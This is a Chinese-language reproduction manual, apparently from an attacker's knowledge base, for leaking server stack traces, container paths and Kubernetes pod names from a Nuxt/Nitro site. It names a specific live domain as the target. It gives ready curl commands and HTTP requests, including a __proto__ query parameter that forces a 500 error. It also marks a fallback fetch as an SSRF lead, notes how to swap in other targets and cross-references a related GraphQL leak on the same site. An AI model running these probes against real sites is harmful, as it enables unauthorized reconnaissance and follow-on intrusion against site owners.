# Nuxt/Nitro 自定义 error handler 堆栈泄露 + /api/healthz 副本名泄露 复现手册

## 前置条件
- 目标为 Nuxt 3 / Nitro SSR 站点（指纹：`/_nuxt/` 静态资源目录、Nitro 打包的 `nitro.mjs` chunk）。
- 匿名可访问 443（HTTPS/HTTP2），**无需任何 Cookie/令牌/凭证**。
- 本机代理故障/污染时先绕过：`curl --noproxy '*'` 或 `env -u http_proxy -u https_proxy -u all_proxy`。
- 本例目标：https://luxiprize.net（换目标时替换 Host）。

## 原理
Nitro 的自定义 error handler 对「框架内部路由」的 404/500 未做脱敏，直接把服务端 Error 对象（含完整堆栈）序列化成 `text/plain` 回显。业务页面路由有前端页面级兜底，但 `/_nuxt/builds/**` 构建元数据路由与部分 `/api/**` handler 异常时落到 error handler 分支 → 服务端堆栈、部署容器绝对路径（`file:///app/server/chunks/nitro/nitro.mjs:行号`）与内部函数调用链全部外泄。

## 步骤 1：框架内部路由 404 → 堆栈回显（主判据）
```
GET /_nuxt/builds/meta/latest.json HTTP/2
Host: luxiprize.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```
或命令行：
```
curl -s --noproxy '*' -i https://<TARGET>/_nuxt/builds/meta/latest.json
```
判据：**HTTP 404 + content-type: text/plain + body 以 `[custom error handler] Error` 开头**，且含 4 帧堆栈：
```
[custom error handler] Error
    at createError$1 (file:///app/server/chunks/nitro/nitro.mjs:952:15)
    at Object.handler (file:///app/server/chunks/nitro/nitro.mjs:7562:13)
    at Object.handler (file:///app/server/chunks/nitro/nitro.mjs:2205:31)
    at async Server.toNodeHandle (file:///app/server/chunks/nitro/nitro.mjs:2483:7)
```
任意不存在的 island/构建键均可触发同一回显（已实测等价键）：`/_nuxt/builds/meta/test.json`、`/_nuxt/builds/meta/0000000000.json`、`/_nuxt/builds/<真实buildId>.json`（本例 buildId `50dfc9c0-da64-4cc5-a38c-f0858fc0fb8c`）。即该 332B 堆栈是「框架内部路由 404」的通用指纹，不依赖具体键名。

## 步骤 2：业务 handler 未捕获异常 → 同类堆栈（附带出网逻辑佐证）
```
GET /api/_nuxt_icon/tabler.json?icons=__proto__ HTTP/2
Host: luxiprize.net
```
```
curl -s --noproxy '*' -i 'https://<TARGET>/api/_nuxt_icon/tabler.json?icons=__proto__'
```
判据：**HTTP 500（约 772B）+ 同一 `[custom error handler]` 前缀**，堆栈含：
- `Error: Failed to fetch fallback icon`
- `defineCachedEventHandler.group` / `_resolve` 等 Nitro 内部帧（`nitro.mjs:7721` / `nitro.mjs:4285`）

附带情报：该报错证明服务端存在「本地图标缺失时回源第三方图标源 fallback fetch」的服务端出网逻辑（SSRF 面候选，待验证 icons/source 参数是否可控指向任意 URL）。

## 步骤 3：健康检查路由无鉴权 → 泄 k8s 副本名
```
GET /api/healthz HTTP/2
Host: luxiprize.net
```
```
curl -s --noproxy '*' https://<TARGET>/api/healthz
```
判据：HTTP 200 + `{"status":"pass","server":"front-end-67b4bf94b6-dqvpx"}`，格式 `front-end-<ReplicaSet hash>-<pod 后缀>`，泄露 Deployment 名（front-end）与副本拓扑。

## 判据汇总（任一成立即记 info-leak）
1. 404 响应 body 含 `[custom error handler] Error` + `file:///app/...` 绝对路径堆栈帧；
2. 500 响应同类堆栈（含 Nitro 内部帧与业务报错原文）；
3. `/api/healthz` 匿名 200 并回显 pod/server 名。

## 失败时的常见原因
- 404/500 返回统一脱敏错误页（HTML 或 JSON，无 `file://` 路径/行号）→ 生产已做 errorHandler 脱敏（Nitro `sanitizeErrors`/自定义 handler 已收敛），本条不成立（即证伪条件）。
- 404 返回正常前端 SPA 页面（text/html）→ 目标非 Nitro SSR、该路径被静态托管/CDN 接管，或走了页面级兜底而非框架内部路由；换 `/_nuxt/builds/meta/latest.json` 再试。
- 502/超时/响应被污染 → 先 `--noproxy '*'` 直连再判定。

## 与同站 /graphql Apollo 堆栈泄露（kb id=803）的区别（勿混淆）
| | 本条（Nitro 层） | id=803（Apollo 层） |
|---|---|---|
| 入口 | `/_nuxt/builds/**` 404、`/api/_nuxt_icon/**` 500、`/api/healthz` | `POST /graphql` FORBIDDEN |
| 机制 | Nitro 自定义 error handler 序列化 Error 对象 | GraphQL `extensions.stacktrace` |
| 容器路径 | `file:///app/server/chunks/nitro/nitro.mjs` | `file:///usr/src/app/lib/directive.js` |
| 额外泄露 | k8s 副本名 front-end-67b4bf94b6-* | 全量 schema、Redis/DB health |

两面互相印证部署结构：前端（`/app` 容器，k8s Deployment `front-end`）与 GraphQL API（`/usr/src/app` 容器）为**不同容器/不同工作目录**，前端是独立 Deployment。

## 情报价值
- 部署结构指纹：`/app` 容器、Nitro 单体 bundle（`nitro.mjs` chunk 路径+行号可跨版本比对）、k8s Deployment `front-end`（ReplicaSet hash `67b4bf94b6`）。
- 行号（952/7562/2205/2483/7721/4285）可当 Nitro 版本侧信道：不同 Nitro 版本行号分布不同，换目标时可比对是否同构建。
- 步骤 2 的 fallback fetch 是 SSRF 候选面（未验证）。